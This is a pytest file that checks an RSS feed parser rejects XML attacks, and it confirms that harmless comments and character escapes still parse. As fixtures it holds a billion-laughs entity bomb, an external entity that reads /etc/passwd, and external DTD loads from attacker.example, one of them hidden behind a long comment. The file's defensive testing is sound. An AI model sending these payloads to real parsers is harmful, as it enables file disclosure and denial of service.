"""XML attacks must be rejected before any entity is expanded or fetched."""
import pytest

from catalystiq.collectors.nse_announcements.parser import FeedParseError, parse_feed

BILLION_LAUGHS = b"""<?xml version="1.0"?>
<!DOCTYPE lolz [
 <!ENTITY lol "lol">
 <!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">
 <!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;">
 <!ENTITY lol4 "&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;">
]><rss><channel><item><title>&lol4;</title></item></channel></rss>"""

EXTERNAL_ENTITY = b"""<?xml version="1.0"?>
<!DOCTYPE r [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<rss><channel><item><title>&xxe;</title><description>x</description></item></channel></rss>"""

PARAMETER_ENTITY = b"""<?xml version="1.0"?>
<!DOCTYPE r [<!ENTITY % remote SYSTEM "http://attacker.example/evil.dtd"> %remote;]>
<rss><channel/></rss>"""

# The old string check only looked at the first 4 KB; this hides a DOCTYPE
# (with an external DTD) behind a 10 KB comment.
DOCTYPE_AFTER_LONG_COMMENT = (b'<?xml version="1.0"?><!--' + b"x" * 10_000 + b'-->'
                              b'<!DOCTYPE rss SYSTEM "http://attacker.example/x.dtd">'
                              b"<rss><channel/></rss>")

PLAIN_DOCTYPE = b'<!DOCTYPE rss><rss version="2.0"><channel/></rss>'


@pytest.mark.parametrize("payload", [
    BILLION_LAUGHS, EXTERNAL_ENTITY, PARAMETER_ENTITY,
    DOCTYPE_AFTER_LONG_COMMENT, PLAIN_DOCTYPE,
], ids=["billion_laughs", "external_entity", "parameter_entity",
        "doctype_after_long_comment", "plain_doctype"])
def test_forbidden_constructs_rejected(payload):
    with pytest.raises(FeedParseError, match="forbidden XML construct"):
        parse_feed(payload, "x")


def test_long_comment_without_doctype_is_fine():
    doc = b"<!--" + b"x" * 10_000 + b"--><rss><channel><item><title>A</title></item></channel></rss>"
    assert parse_feed(doc, "x").items[0].company_name == "A"


def test_character_references_still_work():
    # Standard XML escapes are not entities in the dangerous sense and must parse.
    doc = b"<rss><channel><item><title>A &amp; B &#8377; Ltd</title></item></channel></rss>"
    assert parse_feed(doc, "x").items[0].company_name == "A & B ₹ Ltd"
